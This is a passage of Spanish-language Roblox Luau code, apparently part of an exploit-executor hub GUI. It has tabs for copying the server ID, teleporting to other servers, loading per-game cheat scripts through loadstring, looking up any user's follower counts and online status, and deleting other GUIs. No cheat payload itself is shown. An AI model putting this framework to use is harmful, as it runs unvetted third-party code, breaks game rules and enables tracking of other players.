        local cuadroVerde = Instance.new("Frame")
        cuadroVerde.Name = "CuadroVerde"
        cuadroVerde.Size = UDim2.new(0, 334, 0, 58)
        cuadroVerde.BackgroundColor3 = Color3.fromRGB(46, 139, 87)
        cuadroVerde.BorderSizePixel = 0
        cuadroVerde.LayoutOrder = 1
        cuadroVerde.Parent = serverFrame
        
        local cuadroVerdeCorner = Instance.new("UICorner")
        cuadroVerdeCorner.CornerRadius = UDim.new(0, 8)
        cuadroVerdeCorner.Parent = cuadroVerde
        
        local serverIdLabel = Instance.new("TextLabel")
        serverIdLabel.Size = UDim2.new(1, -10, 1, 0)
        serverIdLabel.Position = UDim2.new(0, 5, 0, 0)
        serverIdLabel.BackgroundTransparency = 1
        serverIdLabel.Text = "Server ID: " .. tostring(game.JobId)
        serverIdLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        serverIdLabel.TextSize = 12
        serverIdLabel.Font = Enum.Font.GothamBold
        serverIdLabel.TextWrapped = true
        serverIdLabel.Parent = cuadroVerde
        
        local botonCopiar = Instance.new("TextButton")
        botonCopiar.Name = "BotonCopiar"
        botonCopiar.Size = UDim2.new(0, 65, 0, 45)
        botonCopiar.BackgroundColor3 = Color3.fromRGB(245, 245, 245)
        botonCopiar.BorderSizePixel = 0
        botonCopiar.Text = "Copiar"
        botonCopiar.TextColor3 = Color3.fromRGB(30, 30, 30)
        botonCopiar.TextSize = 13
        botonCopiar.Font = Enum.Font.GothamBold
        botonCopiar.LayoutOrder = 2
        botonCopiar.AutoButtonColor = false
        botonCopiar.Parent = serverFrame
        
        local botonCopiarCorner = Instance.new("UICorner")
        botonCopiarCorner.CornerRadius = UDim.new(0, 6)
        botonCopiarCorner.Parent = botonCopiar
        
        botonCopiar.MouseEnter:Connect(function()
            botonCopiar.BackgroundColor3 = Color3.fromRGB(220, 220, 220)
        end)
        
        botonCopiar.MouseLeave:Connect(function()
            botonCopiar.BackgroundColor3 = Color3.fromRGB(245, 245, 245)
        end)
        
        botonCopiar.Activated:Connect(function()
            if setclipboard then
                setclipboard(tostring(game.JobId))
                botonCopiar.Text = "¡Listo!"
                task.wait(1)
                botonCopiar.Text = "Copiar"
            else
                botonCopiar.Text = "No Sop."
                task.wait(1)
                botonCopiar.Text = "Copiar"
            end
        end)
        
        local teleportLabel = Instance.new("TextLabel")
        teleportLabel.Size = UDim2.new(1, 0, 0, 25)
        teleportLabel.BackgroundTransparency = 1
        teleportLabel.Text = "Unirse a otro servidor mediante ID:"
        teleportLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        teleportLabel.TextSize = 13
        teleportLabel.Font = Enum.Font.GothamBold
        teleportLabel.TextXAlignment = Enum.TextXAlignment.Left
        teleportLabel.Parent = Contenido
        
        local teleportFrame = Instance.new("Frame")
        teleportFrame.Size = UDim2.new(1, 0, 0, 40)
        teleportFrame.BackgroundTransparency = 1
        teleportFrame.Parent = Contenido
        
        local teleportLayout = Instance.new("UIListLayout")
        teleportLayout.FillDirection = Enum.FillDirection.Horizontal
        teleportLayout.VerticalAlignment = Enum.VerticalAlignment.Center
        teleportLayout.Padding = UDim.new(0, 10)
        teleportLayout.Parent = teleportFrame
        
        local teleportInput = Instance.new("TextBox")
        teleportInput.Size = UDim2.new(0.75, -10, 1, 0)
        teleportInput.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        teleportInput.BorderSizePixel = 0
        teleportInput.PlaceholderText = "Pega el Server ID destino aquí..."
        teleportInput.Text = ""
        teleportInput.TextColor3 = Color3.fromRGB(255, 255, 255)
        teleportInput.PlaceholderColor3 = Color3.fromRGB(180, 180, 180)
        teleportInput.TextSize = 13
        teleportInput.Font = Enum.Font.Gotham
        teleportInput.ClearTextOnFocus = false
        teleportInput.Parent = teleportFrame
        
        local teleportInputCorner = Instance.new("UICorner")
        teleportInputCorner.CornerRadius = UDim.new(0, 6)
        teleportInputCorner.Parent = teleportInput
        
        local teleportBoton = Instance.new("TextButton")
        teleportBoton.Size = UDim2.new(0.25, 0, 1, 0)
        teleportBoton.BackgroundColor3 = Color3.fromRGB(46, 139, 87)
        teleportBoton.BorderSizePixel = 0
        teleportBoton.Text = "ENTER"
        teleportBoton.TextColor3 = Color3.fromRGB(255, 255, 255)
        teleportBoton.TextSize = 13
        teleportBoton.Font = Enum.Font.GothamBold
        teleportBoton.AutoButtonColor = false
        teleportBoton.Parent = teleportFrame
        
        local teleportBotonCorner = Instance.new("UICorner")
        teleportBotonCorner.CornerRadius = UDim.new(0, 6)
        teleportBotonCorner.Parent = teleportBoton
        
        teleportBoton.MouseEnter:Connect(function()
            teleportBoton.BackgroundColor3 = Color3.fromRGB(60, 179, 113)
        end)
        
        teleportBoton.MouseLeave:Connect(function()
            teleportBoton.BackgroundColor3 = Color3.fromRGB(46, 139, 87)
        end)
        
        teleportBoton.Activated:Connect(function()
            local targetId = teleportInput.Text
            if targetId == "" or targetId == " " then return end
            
            teleportBoton.Text = "Conectando..."
            local teleportService = game:GetService("TeleportService")
            local player = game:GetService("Players").LocalPlayer
            
            task.spawn(function()
                local success, err = pcall(function()
                    teleportService:TeleportToPlaceInstance(game.PlaceId, targetId, player)
                end)
                
                if not success then
                    warn("Error al intentar cambiar de servidor: " .. tostring(err))
                    teleportBoton.Text = "¡ID Inválido!"
                    task.wait(1.5)
                    teleportBoton.Text = "ENTER"
                end
            end)
        end)
        
    elseif nombre == "Juego" then
        local placeId = game.PlaceId
        local juegoInfo = juegos[placeId]
        
        local frame = Instance.new("Frame")
        frame.Size = UDim2.new(1, 0, 0, 110)
        frame.BackgroundTransparency = 1
        frame.BorderSizePixel = 0
        frame.Parent = Contenido
        
        local portada = Instance.new("ImageLabel")
        portada.Name = "PortadaJuego"
        portada.Size = UDim2.new(0, 100, 0, 100)
        portada.Position = UDim2.new(0, 0, 0, 5)
        portada.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        portada.BorderSizePixel = 0
        portada.Parent = frame
        
        local portadaCorner = Instance.new("UICorner")
        portadaCorner.CornerRadius = UDim.new(0, 12)
        portadaCorner.Parent = portada
        
        task.spawn(function()
            local marketplace = game:GetService("MarketplaceService")
            local success, info = pcall(function()
                return marketplace:GetProductInfo(placeId)
            end)
            
            if success and info then
                portada.Image = "rbxassetid://" .. tostring(info.IconImageAssetId)
            else
                portada.Image = "rbxthumb://type=GameIcon&id=" .. tostring(placeId) .. "&w=150&h=150"
            end
        end)
        
        local nombreJuego = Instance.new("TextLabel")
        nombreJuego.Size = UDim2.new(1, -115, 0, 40)
        nombreJuego.Position = UDim2.new(0, 115, 0, 5)
        nombreJuego.BackgroundTransparency = 1
        nombreJuego.Text = juegoInfo and juegoInfo.NombreJuego or "Juego actual"
        nombreJuego.TextColor3 = Color3.fromRGB(255, 75, 75)
        nombreJuego.TextSize = 16
        nombreJuego.Font = Enum.Font.GothamBold
        nombreJuego.TextXAlignment = Enum.TextXAlignment.Left
        nombreJuego.TextWrapped = true
        nombreJuego.Parent = frame
        
        local verJuegos = Instance.new("TextButton")
        verJuegos.Size = UDim2.new(0, 210, 0, 35)
        verJuegos.Position = UDim2.new(0, 115, 0, 50)
        verJuegos.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        verJuegos.BorderSizePixel = 0
        verJuegos.Text = "ver juegos disponibles"
        verJuegos.TextColor3 = Color3.fromRGB(255, 255, 255)
        verJuegos.TextSize = 14
        verJuegos.Font = Enum.Font.GothamBold
        verJuegos.AutoButtonColor = false
        verJuegos.Parent = frame
        
        local verJuegosCorner = Instance.new("UICorner")
        verJuegosCorner.CornerRadius = UDim.new(0, 6)
        verJuegosCorner.Parent = verJuegos
        
        verJuegos.MouseEnter:Connect(function()
            verJuegos.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
        end)
        
        verJuegos.MouseLeave:Connect(function()
            verJuegos.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        end)
        
        verJuegos.Activated:Connect(function()
            if Ventana:FindFirstChild("MiniVentanaJuegos") then return end
            
            local miniVentana = Instance.new("Frame")
            miniVentana.Name = "MiniVentanaJuegos"
            miniVentana.Size = UDim2.new(0, 300, 0, 220)
            miniVentana.Position = UDim2.new(0.5, -150, 0.5, -110)
            miniVentana.BackgroundColor3 = Color3.fromRGB(55, 25, 85)
            miniVentana.BorderSizePixel = 0
            miniVentana.ZIndex = 10
            miniVentana.Parent = Ventana
            
            local miniCorner = Instance.new("UICorner")
            miniCorner.CornerRadius = UDim.new(0, 8)
            miniCorner.Parent = miniVentana
            
            local cerrar = Instance.new("TextButton")
            cerrar.Size = UDim2.new(0, 30, 0, 30)
            cerrar.Position = UDim2.new(0, 8, 0, 8)
            cerrar.BackgroundTransparency = 1
            cerrar.Text = "X"
            cerrar.TextColor3 = Color3.fromRGB(255, 75, 75)
            cerrar.TextSize = 16
            cerrar.Font = Enum.Font.GothamBold
            cerrar.ZIndex = 11
            cerrar.Parent = miniVentana
            
            cerrar.Activated:Connect(function()
                miniVentana:Destroy()
            end)
            
            local scroll = Instance.new("ScrollingFrame")
            scroll.Size = UDim2.new(1, -20, 1, -50)
            scroll.Position = UDim2.new(0, 10, 0, 45)
            scroll.BackgroundTransparency = 1
            scroll.BorderSizePixel = 0
            scroll.ScrollBarThickness = 4
            scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
            scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
            scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
            scroll.ZIndex = 11
            scroll.Parent = miniVentana
            
            local scrollLayout = Instance.new("UIListLayout")
            scrollLayout.SortOrder = Enum.SortOrder.LayoutOrder
            scrollLayout.Padding = UDim.new(0, 8)
            scrollLayout.Parent = scroll
            
            local count = 0
            for id, info in pairs(juegos) do
                if type(info) == "table" then
                    count = count + 1
                    local itemFrame = Instance.new("Frame")
                    itemFrame.Size = UDim2.new(1, 0, 0, 45)
                    itemFrame.BackgroundTransparency = 1
                    itemFrame.LayoutOrder = count
                    itemFrame.Parent = scroll
                    
                    local itemIcon = Instance.new("ImageLabel")
                    itemIcon.Size = UDim2.new(0, 40, 0, 40)
                    itemIcon.Position = UDim2.new(0, 5, 0, 2)
                    itemIcon.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                    itemIcon.BorderSizePixel = 0
                    itemIcon.Parent = itemFrame
                    
                    local itemIconCorner = Instance.new("UICorner")
                    itemIconCorner.CornerRadius = UDim.new(0, 6)
                    itemIconCorner.Parent = itemIcon
                    
                    task.spawn(function()
                        local marketplace = game:GetService("MarketplaceService")
                        local success, productInfo = pcall(function()
                            return marketplace:GetProductInfo(id)
                        end)
                        
                        if success and productInfo then
                            itemIcon.Image = "rbxassetid://" .. tostring(productInfo.IconImageAssetId)
                        else
                            itemIcon.Image = "rbxthumb://type=GameIcon&id=" .. tostring(id) .. "&w=150&h=150"
                        end
                    end)
                    
                    local itemLabel = Instance.new("TextLabel")
                    itemLabel.Size = UDim2.new(1, -55, 1, 0)
                    itemLabel.Position = UDim2.new(0, 55, 0, 0)
                    itemLabel.BackgroundTransparency = 1
                    itemLabel.Text = info.NombreJuego
                    itemLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                    itemLabel.TextSize = 13
                    itemLabel.Font = Enum.Font.GothamBold
                    itemLabel.TextXAlignment = Enum.TextXAlignment.Left
                    itemLabel.TextWrapped = true
                    itemLabel.Parent = itemFrame
                end
            end
        end)
        
        if juegoInfo then
            local scriptJuegoActivo = false
            local botonScript = Instance.new("TextButton")
            botonScript.Size = UDim2.new(1, 0, 0, 50)
            botonScript.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
            botonScript.BorderSizePixel = 0
            botonScript.Text = "ejecutar scrit del juego"
            botonScript.TextColor3 = Color3.fromRGB(255, 255, 255)
            botonScript.TextSize = 15
            botonScript.Font = Enum.Font.GothamBold
            botonScript.AutoButtonColor = false
            botonScript.Parent = Contenido
            
            local botonScriptCorner = Instance.new("UICorner")
            botonScriptCorner.CornerRadius = UDim.new(0, 8)
            botonScriptCorner.Parent = botonScript
            
            botonScript.Activated:Connect(function()
                if not scriptJuegoActivo then
                    local func, err = loadstring(juegoInfo.Script)
                    if func then
                        task.spawn(func)
                        scriptJuegoActivo = true
                        botonScript.Text = "desactivar scrit del juego"
                        botonScript.BackgroundColor3 = Color3.fromRGB(180, 50, 50)
                    else
                        warn("Error ejecutando script: " .. tostring(err))
                    end
                else
                    local coreGui = game:GetService("CoreGui")
                    local player = game:GetService("Players").LocalPlayer
                    
                    for _, gui in ipairs(coreGui:GetChildren()) do
                        if gui.Name == juegoInfo.GuiName then
                            gui:Destroy()
                        end
                    end
                    
                    if player then
                        local playerGui = player:FindFirstChildOfClass("PlayerGui")
                        if playerGui then
                            for _, gui in ipairs(playerGui:GetChildren()) do
                                if gui.Name == juegoInfo.GuiName then
                                    gui:Destroy()
                                end
                            end
                        end
                    end
                    
                    scriptJuegoActivo = false
                    botonScript.Text = "ejecutar scrit del juego"
                    botonScript.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                end
            end)
        else
            local noScripts = Instance.new("TextLabel")
            noScripts.Size = UDim2.new(1, 0, 0, 40)
            noScripts.BackgroundTransparency = 1
            noScripts.Text = "Este juego no tiene scrits disponibles"
            noScripts.TextColor3 = Color3.fromRGB(255, 255, 255)
            noScripts.TextSize = 15
            noScripts.Font = Enum.Font.Gotham
            noScripts.TextWrapped = true
            noScripts.Parent = Contenido
        end
        
    elseif nombre == "Usuarios" then
        local mainFrame = Instance.new("Frame")
        mainFrame.Size = UDim2.new(1, 0, 0, 35)
        mainFrame.BackgroundTransparency = 1
        mainFrame.Parent = Contenido
        
        local searchLayout = Instance.new("UIListLayout")
        searchLayout.FillDirection = Enum.FillDirection.Horizontal
        searchLayout.SortOrder = Enum.SortOrder.LayoutOrder
        searchLayout.Padding = UDim.new(0, 8)
        searchLayout.Parent = mainFrame
        
        local searchInput = Instance.new("TextBox")
        searchInput.Size = UDim2.new(0.5, -10, 1, 0)
        searchInput.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        searchInput.BorderSizePixel = 0
        searchInput.PlaceholderText = "Username o ID..."
        searchInput.Text = ""
        searchInput.TextColor3 = Color3.fromRGB(255, 255, 255)
        searchInput.PlaceholderColor3 = Color3.fromRGB(180, 180, 180)
        searchInput.TextSize = 13
        searchInput.Font = Enum.Font.Gotham
        searchInput.ClearTextOnFocus = true
        searchInput.LayoutOrder = 1
        searchInput.Parent = mainFrame
        
        local searchInputCorner = Instance.new("UICorner")
        searchInputCorner.CornerRadius = UDim.new(0, 6)
        searchInputCorner.Parent = searchInput
        
        local buscarBtn = Instance.new("TextButton")
        buscarBtn.Size = UDim2.new(0.25, -5, 1, 0)
        buscarBtn.BackgroundColor3 = Color3.fromRGB(30, 144, 255)
        buscarBtn.BorderSizePixel = 0
        buscarBtn.Text = "Buscar"
        buscarBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
        buscarBtn.TextSize = 13
        buscarBtn.Font = Enum.Font.GothamBold
        buscarBtn.LayoutOrder = 2
        buscarBtn.AutoButtonColor = false
        buscarBtn.Parent = mainFrame
        
        local buscarBtnCorner = Instance.new("UICorner")
        buscarBtnCorner.CornerRadius = UDim.new(0, 6)
        buscarBtnCorner.Parent = buscarBtn
        
        local serverBtn = Instance.new("TextButton")
        serverBtn.Size = UDim2.new(0.25, -5, 1, 0)
        serverBtn.BackgroundColor3 = Color3.fromRGB(46, 139, 87)
        serverBtn.BorderSizePixel = 0
        serverBtn.Text = "Server"
        serverBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
        serverBtn.TextSize = 13
        serverBtn.Font = Enum.Font.GothamBold
        serverBtn.LayoutOrder = 3
        serverBtn.AutoButtonColor = false
        serverBtn.Parent = mainFrame
        
        local serverBtnCorner = Instance.new("UICorner")
        serverBtnCorner.CornerRadius = UDim.new(0, 6)
        serverBtnCorner.Parent = serverBtn
        
        local infoFrame = Instance.new("Frame")
        infoFrame.Size = UDim2.new(1, 0, 0, 165)
        infoFrame.BackgroundTransparency = 1
        infoFrame.Parent = Contenido
        
        local avatarImage = Instance.new("ImageLabel")
        avatarImage.Size = UDim2.new(0, 110, 0, 160)
        avatarImage.Position = UDim2.new(0, 5, 0, 5)
        avatarImage.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        avatarImage.BorderSizePixel = 0
        avatarImage.Visible = false
        avatarImage.Parent = infoFrame
        
        local avatarCorner = Instance.new("UICorner")
        avatarCorner.CornerRadius = UDim.new(0, 8)
        avatarCorner.Parent = avatarImage
        
        local infoLabelsFrame = Instance.new("Frame")
        infoLabelsFrame.Size = UDim2.new(1, -130, 1, 0)
        infoLabelsFrame.Position = UDim2.new(0, 125, 0, 5)
        infoLabelsFrame.BackgroundTransparency = 1
        infoLabelsFrame.Parent = infoFrame
        
        local infoLabelsLayout = Instance.new("UIListLayout")
        infoLabelsLayout.SortOrder = Enum.SortOrder.LayoutOrder
        infoLabelsLayout.Padding = UDim.new(0, 4)
        infoLabelsLayout.Parent = infoLabelsFrame
        
        local function crearLabel(texto, layoutOrder)
            local label = Instance.new("TextLabel")
            label.Size = UDim2.new(1, 0, 0, 22)
            label.BackgroundTransparency = 1
            label.TextColor3 = Color3.fromRGB(255, 255, 255)
            label.TextSize = 13
            label.Font = Enum.Font.GothamBold
            label.TextXAlignment = Enum.TextXAlignment.Left
            label.LayoutOrder = layoutOrder
            label.Parent = infoLabelsFrame
            return label
        end
        
        local idLabel = crearLabel("", 1)
        local amigosLabel = crearLabel("", 2)
        local seguidoresLabel = crearLabel("", 3)
        local seguidosLabel = crearLabel("", 4)
        
        local function mostrarInfoUsuario(userId, username)
            avatarImage.Image = "rbxthumb://type=Avatar&id=" .. tostring(userId) .. "&w=150&h=150"
            avatarImage.Visible = true
            idLabel.Text = "ID: " .. tostring(userId)
            amigosLabel.Text = "Amigos: Cargando..."
            seguidoresLabel.Text = "Seguidores: Cargando..."
            seguidosLabel.Text = "Seguidos: Cargando..."
            
            local estadoLabel = infoLabelsFrame:FindFirstChild("LabelEstado") or Instance.new("TextLabel")
            if not estadoLabel.Parent then
                estadoLabel.Name = "LabelEstado"
                estadoLabel.Size = UDim2.new(1, 0, 0, 22)
                estadoLabel.BackgroundTransparency = 1
                estadoLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                estadoLabel.TextSize = 13
                estadoLabel.Font = Enum.Font.GothamBold
                estadoLabel.TextXAlignment = Enum.TextXAlignment.Left
                estadoLabel.LayoutOrder = 5
                estadoLabel.Parent = infoLabelsFrame
            end
            estadoLabel.Text = "Estado: Cargando..."
            
            task.spawn(function()
                pcall(function()
                    game:GetService("ContentProvider"):PreloadAsync({avatarImage})
                end)
            end)
            
            task.spawn(function()
                local players = game:GetService("Players")
                local success, friends = pcall(function()
                    return players:GetFriendsAsync(userId)
                end)
                
                if success and friends then
                    local count = 0
                    pcall(function()
                        while not friends.IsFinished do
                            count = count + #friends:GetCurrentPage()
                            friends:AdvanceToNextPageAsync()
                        end
                        count = count + #friends:GetCurrentPage()
                    end)
                    amigosLabel.Text = "Amigos: " .. tostring(count)
                else
                    amigosLabel.Text = "Amigos: -"
                end
            end)
            
            task.spawn(function()
                local httpService = game:GetService("HttpService")
                local requestFunc = request or (http_request or syn)
                if requestFunc then
                    local success, response = pcall(function()
                        return requestFunc({
                            Url = "https://users.roblox.com/v1/users/" .. tostring(userId) .. "/followers/count",
                            Method = "GET"
                        })
                    end)
                    
                    if success and response then
                        local data = httpService:JSONDecode(response.Body)
                        seguidoresLabel.Text = "Seguidores: " .. tostring(data.count or 0)
                    else
                        seguidoresLabel.Text = "Seguidores: N/A"
                    end
                    
                    local success2, response2 = pcall(function()
                        return requestFunc({
                            Url = "https://users.roblox.com/v1/users/" .. tostring(userId) .. "/followings/count",
                            Method = "GET"
                        })
                    end)
                    
                    if success2 and response2 then
                        local data2 = httpService:JSONDecode(response2.Body)
                        seguidosLabel.Text = "Seguidos: " .. tostring(data2.count or 0)
                    else
                        seguidosLabel.Text = "Seguidos: N/A"
                    end
                    
                    local success3, response3 = pcall(function()
                        return requestFunc({
                            Url = "https://presence.roblox.com/v1/presence/users",
                            Method = "POST",
                            Headers = {
                                ["Content-Type"] = "application/json"
                            },
                            Body = httpService:JSONEncode({
                                userIds = {userId}
                            })
                        })
                    end)
                    
                    if success3 and response3 then
                        local data3 = httpService:JSONDecode(response3.Body)
                        if data3 and data3.userPresences and data3.userPresences[1] then
                            if data3.userPresences[1].userPresenceType == 0 then
                                estadoLabel.Text = "Estado: Offline"
                                estadoLabel.TextColor3 = Color3.fromRGB(150, 150, 150)
                            else
                                estadoLabel.Text = "Estado: Online"
                                estadoLabel.TextColor3 = Color3.fromRGB(50, 205, 50)
                            end
                        else
                            estadoLabel.Text = "Estado: Desconocido"
                        end
                    else
                        estadoLabel.Text = "Estado: N/A"
                    end
                else
                    seguidoresLabel.Text = "Seguidores: No Soportado"
                    seguidosLabel.Text = "Seguidos: No Soportado"
                    estadoLabel.Text = "Estado: No Soportado"
                end
            end)
        end
        
        buscarBtn.Activated:Connect(function()
            local input = searchInput.Text
            if input == "" then return end
            
            local players = game:GetService("Players")
            task.spawn(function()
                if tonumber(input) then
                    local success, name = pcall(function()
                        return players:GetNameFromUserIdAsync(tonumber(input))
                    end)
                    if success then
                        mostrarInfoUsuario(tonumber(input), name)
                    end
                else
                    local success, id = pcall(function()
                        return players:GetUserIdFromNameAsync(input)
                    end)
                    if success then
                        mostrarInfoUsuario(id, input)
                    end
                end
            end)
        end)
        
        serverBtn.Activated:Connect(function()
            if Ventana:FindFirstChild("MiniVentanaServer") then return end
            
            local miniVentana = Instance.new("Frame")
            miniVentana.Name = "MiniVentanaServer"
            miniVentana.Size = UDim2.new(0, 280, 0, 200)
            miniVentana.Position = UDim2.new(0.5, -140, 0.5, -100)
            miniVentana.BackgroundColor3 = Color3.fromRGB(55, 25, 85)
            miniVentana.BorderSizePixel = 0
            miniVentana.ZIndex = 20
            miniVentana.Parent = Ventana
            
            local miniCorner = Instance.new("UICorner")
            miniCorner.CornerRadius = UDim.new(0, 8)
            miniCorner.Parent = miniVentana
            
            local cerrar = Instance.new("TextButton")
            cerrar.Size = UDim2.new(0, 25, 0, 25)
            cerrar.Position = UDim2.new(0, 6, 0, 6)
            cerrar.BackgroundTransparency = 1
            cerrar.Text = "X"
            cerrar.TextColor3 = Color3.fromRGB(255, 75, 75)
            cerrar.TextSize = 15
            cerrar.Font = Enum.Font.GothamBold
            cerrar.ZIndex = 21
            cerrar.Parent = miniVentana
            
            cerrar.Activated:Connect(function()
                miniVentana:Destroy()
            end)
            
            local scroll = Instance.new("ScrollingFrame")
            scroll.Size = UDim2.new(1, -16, 1, -40)
            scroll.Position = UDim2.new(0, 8, 0, 35)
            scroll.BackgroundTransparency = 1
            scroll.BorderSizePixel = 0
            scroll.ScrollBarThickness = 5
            scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
            scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
            scroll.AutomaticCanvasSize = Enum.AutomaticSize.XY
            scroll.ZIndex = 21
            scroll.Parent = miniVentana
            
            local scrollLayout = Instance.new("UIListLayout")
            scrollLayout.SortOrder = Enum.SortOrder.Name
            scrollLayout.Padding = UDim.new(0, 6)
            scrollLayout.Parent = scroll
            
            local players = game:GetService("Players")
            for _, player in ipairs(players:GetPlayers()) do
                local playerBtn = Instance.new("TextButton")
                playerBtn.Name = player.Name
                playerBtn.Size = UDim2.new(0, 240, 0, 35)
                playerBtn.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                playerBtn.BorderSizePixel = 0
                playerBtn.Text = ""
                playerBtn.AutoButtonColor = false
                playerBtn.ZIndex = 22
                playerBtn.LayoutOrder = player.Name
                playerBtn.Parent = scroll
                
                local playerBtnCorner = Instance.new("UICorner")
                playerBtnCorner.CornerRadius = UDim.new(0, 5)
                playerBtnCorner.Parent = playerBtn
                
                local avatar = Instance.new("ImageLabel")
                avatar.Size = UDim2.new(0, 27, 0, 27)
                avatar.Position = UDim2.new(0, 6, 0.5, -13)
                avatar.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
                avatar.BorderSizePixel = 0
                avatar.Image = "rbxthumb://type=AvatarHeadShot&id=" .. tostring(player.UserId) .. "&w=150&h=150"
                avatar.ZIndex = 23
                avatar.Parent = playerBtn
                
                local avatarCorner = Instance.new("UICorner")
                avatarCorner.CornerRadius = UDim.new(0, 13)
                avatarCorner.Parent = avatar
                
                local nameLabel = Instance.new("TextLabel")
                nameLabel.Size = UDim2.new(1, -45, 1, 0)
                nameLabel.Position = UDim2.new(0, 40, 0, 0)
                nameLabel.BackgroundTransparency = 1
                nameLabel.Text = player.Name
                nameLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                nameLabel.TextSize = 13
                nameLabel.Font = Enum.Font.GothamBold
                nameLabel.TextXAlignment = Enum.TextXAlignment.Left
                nameLabel.ZIndex = 23
                nameLabel.Parent = playerBtn
                
                playerBtn.MouseEnter:Connect(function()
                    playerBtn.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
                end)
                
                playerBtn.MouseLeave:Connect(function()
                    playerBtn.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                end)
                
                playerBtn.Activated:Connect(function()
                    mostrarInfoUsuario(player.UserId, player.Name)
                    miniVentana:Destroy()
                end)
            end
        end)
        
    elseif nombre == "Eliminador de gui" then
        local scroll = Instance.new("ScrollingFrame")
        scroll.Name = "ListaGuisScroll"
        scroll.Size = UDim2.new(1, 0, 0, 210)
        scroll.BackgroundTransparency = 1
        scroll.BorderSizePixel = 0
        scroll.ScrollBarThickness = 5
        scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
        scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
        scroll.AutomaticCanvasSize = Enum.AutomaticSize.XY
        scroll.Parent = Contenido
        
        local scrollLayout = Instance.new("UIListLayout")
        scrollLayout.SortOrder = Enum.SortOrder.Name
        scrollLayout.Padding = UDim.new(0, 5)
        scrollLayout.Parent = scroll
        
        task.spawn(function()
            while scroll and scroll.Parent == Contenido do
                local coreGui = game:GetService("CoreGui")
                local player = game:GetService("Players").LocalPlayer
                local juegoInfo = juegos[game.PlaceId]
                local guiNameActual = juegoInfo and juegoInfo.GuiName
                
                local guisToShow = {}
                
                for _, gui in ipairs(coreGui:GetChildren()) do
                    if gui:IsA("ScreenGui") and gui.Name ~= "RobloxGui" and gui.Name ~= "CoreGui" and gui.Name ~= "ShadowcoderExecutor" and gui.Name ~= guiNameActual then
                        table.insert(guisToShow, gui)
                    end
                end
                
                if player then
                    local playerGui = player:FindFirstChildOfClass("PlayerGui")
                    if playerGui then
                        for _, gui in ipairs(playerGui:GetChildren()) do
                            if gui:IsA("ScreenGui") and gui.Name ~= "ShadowcoderExecutor" and gui.Name ~= guiNameActual and gui.Name ~= "Ventana" and gui.Name ~= "Contenido" then
                                table.insert(guisToShow, gui)
                            end
                        end
                    end
                end
                
                for _, child in ipairs(scroll:GetChildren()) do
                    if child:IsA("Frame") then
                        local guiRef = child:FindFirstChild("GuiRef")
                        if not guiRef or not guiRef.Value or not guiRef.Value.Parent then
                            child:Destroy()
                        end
                    end
                end
                
                for _, gui in ipairs(guisToShow) do
                    local frameName = "Fila_" .. gui.Name
                    if not scroll:FindFirstChild(frameName) then
                        local frame = Instance.new("Frame")
                        frame.Name = frameName
                        frame.Size = UDim2.new(1, 0, 0, 35)
                        frame.BackgroundTransparency = 1
                        
                        local frameLayout = Instance.new("UIListLayout")
                        frameLayout.FillDirection = Enum.FillDirection.Horizontal
                        frameLayout.VerticalAlignment = Enum.VerticalAlignment.Center
                        frameLayout.Padding = UDim.new(0, 10)
                        frameLayout.Parent = frame
                        
                        local guiRef = Instance.new("ObjectValue")
                        guiRef.Name = "GuiRef"
                        guiRef.Value = gui
                        guiRef.Parent = frame
                        
                        local label = Instance.new("TextLabel")
                        label.Size = UDim2.new(0, 250, 1, 0)
                        label.BackgroundTransparency = 1
                        label.Text = gui.Name
                        label.TextColor3 = Color3.fromRGB(255, 255, 255)
                        label.TextSize = 14
                        label.Font = Enum.Font.Gotham
                        label.TextXAlignment = Enum.TextXAlignment.Left
                        label.Parent = frame
                        
                        local deleteBtn = Instance.new("TextButton")
                        deleteBtn.Size = UDim2.new(0, 35, 0, 30)
                        deleteBtn.BackgroundColor3 = Color3.fromRGB(180, 45, 45)
                        deleteBtn.Text = "🗑️"
                        deleteBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
                        deleteBtn.TextSize = 14
                        deleteBtn.Font = Enum.Font.GothamBold
                        deleteBtn.AutoButtonColor = false
                        deleteBtn.Parent = frame
                        
                        local deleteBtnCorner = Instance.new("UICorner")
                        deleteBtnCorner.CornerRadius = UDim.new(0, 5)
                        deleteBtnCorner.Parent = deleteBtn
                        
                        deleteBtn.MouseEnter:Connect(function()
                            deleteBtn.BackgroundColor3 = Color3.fromRGB(220, 55, 55)
                        end)
                        
                        deleteBtn.MouseLeave:Connect(function()
                            deleteBtn.BackgroundColor3 = Color3.fromRGB(180, 45, 45)
                        end)
                        
                        deleteBtn.Activated:Connect(function()
                            if gui and gui.Parent then
                                gui:Destroy()
                            end
                            frame:Destroy()
                        end)
                        
                        frame.Parent = scroll
                    end
                end
                
                task.wait(1)
            end
        end)
    else
        local placeholder = Instance.new("TextLabel")
        placeholder.Size = UDim2.new(1, 0, 0, 50)
        placeholder.BackgroundTransparency = 1
        placeholder.Text = "En programación..."
        placeholder.TextColor3 = Color3.fromRGB(255, 255, 255)
        placeholder.TextSize = 16
        placeholder.Font = Enum.Font.Gotham
        placeholder.TextWrapped = true
        placeholder.Parent = Contenido
    end
